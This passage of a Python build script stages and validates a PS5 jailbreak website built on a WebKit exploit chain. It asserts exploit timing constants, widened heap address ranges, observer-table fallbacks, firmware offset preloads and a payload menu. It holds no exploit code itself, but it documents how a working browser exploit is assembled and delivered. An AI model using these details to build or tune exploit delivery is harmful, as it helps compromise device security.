    if boot_text.count("p12fdFastTiming") != 2:
        raise SystemExit("boot.fast.js fast spin helper is missing")
    if boot_text.count("window.__PS5_SAFE_TIMING") != 5:
        raise SystemExit("boot.fast.js safe-timing switch is missing")
    if (
        "Math.ceil(ms * 0.02)" not in boot_text
        or ": 1000000;" not in boot_text
        or "? 10000000 : 1000000000;" not in boot_text
        or "!window.__PS5_SAFE_TIMING) ? 1000000 : 100000000);" not in boot_text
    ):
        raise SystemExit("boot.fast.js fast timing values are missing")
    fr_text = (stage / "src" / "webkit" / "fontranges-entry.js").read_text(encoding="utf-8")
    if "Math.ceil(ms * 0.025)" not in fr_text or fr_text.count("__PS5_SAFE_TIMING") != 3:
        raise SystemExit("fontranges-entry.js fast timing values are missing")
    if "? 100 : 4)" not in fr_text:
        raise SystemExit("fontranges-entry.js fast stage delays are missing")
    arw_text = (stage / "src" / "webkit" / "arw.js").read_text(encoding="utf-8")
    if arw_text.count("__PS5_SAFE_TIMING") != 2 or "? 2 : 25)" not in arw_text or "? 2 : 16)" not in arw_text:
        raise SystemExit("arw.js fast timing values are missing")
    if arw_text.count("0x1002000000") != 0 or arw_text.count("0x1080000000") != 8:
        raise SystemExit("arw.js heap range checks are not widened to 0x1080000000")
    if "window.__ELNO_T_NATIVE = Date.now();" not in fr_text:
        raise SystemExit("fontranges-entry.js does not mark the native chain start")
    if main_text.count("window.__ELNO_JB_SECS = ") != 1 or "Jailbreak time:" not in main_text:
        raise SystemExit("main.js does not record the jailbreak time")
    if "window.__ELNO_T_NATIVE" not in main_text or "Page build " not in main_text or "__ELNO_T_SCRIPTS" not in main_text:
        raise SystemExit("main.js does not log the page build and time split")
    if "elnoJailbreakSuccess" not in main_text or "elnoJailbreakFail" not in main_text:
        raise SystemExit("main.js does not report success and failure to the custom jailbreak page")
    for ref in ("fr_try_next_candidate", "fr_walk_note", "fr_wrapper_fallback", "fr_obs_table_buckets"):
        if ref not in fr_text:
            raise SystemExit(f"fontranges-entry.js is missing {ref}")
    if "for (let ob = 0; ob < 8; ob++)" in fr_text or "fr_abort('invalid-callable-wrapper')" in fr_text:
        raise SystemExit("fontranges-entry.js still aborts on the first observer table entry")
    menu_text = (stage / "src" / "menu.js").read_text(encoding="utf-8")
    for ref in (
        "elnino_chain_syscall",
        "payloads/manifest.json",
        "elnino_menu_open",
        "Works on ",
        "elno_menu_chain_ready",
        "elno_menu_release_grooming",
        "elno_menu_fetch_elf_buffer_sync",
        "elno_menu_offline_update",
        "elno_menu_offline_progress",
        "elno_menu_auto_swap",
        "elno_menu_show",
        "elno_menu_start_render",
        "elno_menu_refresh_fw",
        "elno_menu_supported_fws",
        "elno_menu_view_fw",
        "elno_menu_supports",
        "elno_menu_needs_ready",
        "supportedFirmwares",
        "menu-visible",
        "elno_menu_clear_click",
        "elno_menu_clear_appcache",
        "elno_menu_clear_cookies",
        "elno_menu_reload_click",
        "elno_menu_check_loader_click",
        "elno_menu_copy_logs_click",
        "elno_menu_tools_init",
        "elno_menu_rgb_show",
        "elno_menu_autoload_get",
        "elno_menu_autoload_click",
        "elno_menu_autoload_send",
        "elno_autoload_pldmgr",
        "__ELNO_JB_SCROLL_DELAY_MS",
        "Auto-send Payload Manager: ",
        "Jailbreak site upgraded by kaister made by ascend and breadjs",
        "Needs internet",
        "Send this first",
        "needsInternet",
    ):
        if ref not in menu_text:
            raise SystemExit(f"menu.js is missing {ref}")
    jailbreak_text = (stage / "src" / "jailbreak.js").read_text(encoding="utf-8")
    for ref in (
        "window.elnoStartChain",
        "script.src = 'src/main.js';",
        "DOMContentLoaded",
    ):
        if ref not in jailbreak_text:
            raise SystemExit(f"jailbreak.js is missing {ref}")
    for gone in ("elno-chain", "elno-arena", "elno-ps5", "unlockAchievement", "buildChains"):
        if gone in jailbreak_text:
            raise SystemExit(f"jailbreak.js must not contain the chain system code: {gone}")
    if "elnoJailbreakSuccess" in menu_text and "elnoJailbreakAchievementUnlock" in menu_text:
        raise SystemExit("jailbreak hooks belong in src/jailbreak.js and src/main.js, not src/menu.js")
    jailbreak_css_text = (stage / "jailbreak.css").read_text(encoding="utf-8")
    for ref in (
        ".elno-hero",
        ".elno-credits",
        "body.menu-open .intro.elno-hero",
    ):
        if ref not in jailbreak_css_text:
            raise SystemExit(f"jailbreak.css is missing {ref}")
    for gone in (".elno-arena", ".elno-chain", ".elno-burst", ".elno-achievement", ".elno-prompt", ".elno-sparks"):
        if gone in jailbreak_css_text:
            raise SystemExit(f"jailbreak.css must not contain the chain system styles: {gone}")
    if re.search(r'<section id="payload-menu"[^>]*\bhidden\b', index_text):
        raise SystemExit("index.html must show the payload menu from the first load")
    for marker in ('id="payload-menu-sub"', "Not jailbroken yet"):
        if marker not in index_text:
            raise SystemExit(f"index.html is missing {marker}")
    if "id=\"elno-autoload-toggle\"" not in index_text or "elno-rgb" not in index_text:
        raise SystemExit("index.html is missing the auto-send toggle or the RGB note")
    if (
        '<script defer src="src/menu.js"></script>' not in index_text
        or '<link rel="preload" as="script" href="src/main.js" />' not in index_text
    ):
        raise SystemExit("index.html does not defer menu.js and preload src/main.js")
    for pre in ("src/native/boot.fast.js", "src/firmware/offsets/14.23.js", "src/firmware/calibration/14.23.js"):
        if f'<link rel="preload" as="script" href="{pre}" />' not in index_text:
            raise SystemExit(f"index.html does not preload {pre}")
    if tuple(supported_fws) != PRELOAD_FIRMWARES:
        raise SystemExit("PRELOAD_FIRMWARES must match payloads.json supportedFirmwares")
    main_lf = main_text.replace("\r\n", "\n")
    par_start = main_lf.find("await load_scripts_parallel([\n    `src/firmware/offsets/")
    par_end = main_lf.find("  ]);\n", par_start)
    if (
        par_start < 0
        or par_end < 0
        or "if (typeof OFFSETS === 'undefined'" in main_lf[par_start:par_end]
        or main_lf.find("if (typeof OFFSETS === 'undefined'") < par_end
    ):
        raise SystemExit("main.js chain batch is malformed: offsets checks must come after the parallel load")
    menu_css_text = (stage / "menu.css").read_text(encoding="utf-8")
    if "html.menu-visible" not in menu_css_text or "body.menu-visible .page" not in menu_css_text:
        raise SystemExit("menu.css does not make the page scroll while the list shows before the jailbreak")
    if ".elno-tool-btn" not in menu_css_text:
        raise SystemExit("menu.css does not style the clear-cache button")
    if ".elno-rgb" not in menu_css_text or "@keyframes elno-rgb" not in menu_css_text:
        raise SystemExit("menu.css does not animate the RGB note")
    if ".elno-autoload-warn" not in menu_css_text:
        raise SystemExit("menu.css does not style the autoload warning")
    for key in ("works", "unconfirmed", "cannot"):
        if not manifest.get(key):
            raise SystemExit(f"payloads.json: {key} list is empty")

    file_count = sum(1 for p in stage.rglob("*") if p.is_file())
    print(f"ElNino commit: {ELNINO_COMMIT}")
    print(f"Payloads: {len(manifest['works'])} works ({payload_bytes} bytes), "
          f"{len(manifest['unconfirmed'])} unconfirmed, {len(manifest['cannot'])} cannot work; "
          f"firmware: {', '.join(supported_fws)}")
    print(
        f"Offline cache: {len(appcache_lines)} entries, {cache_bytes} bytes "
        f"(limit {APP_CACHE_MAX_BYTES}), online-only payloads: {len(needs_internet)}"
    )
    print(f"Staged payload menu site: {file_count} files in {stage}")


def main() -> int:
    parser = argparse.ArgumentParser()
    parser.add_argument("--stage", default="build/site")
    args = parser.parse_args()
    stage = Path(args.stage)
    if not stage.is_absolute():
        stage = ROOT / stage
    stage_site(stage)
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
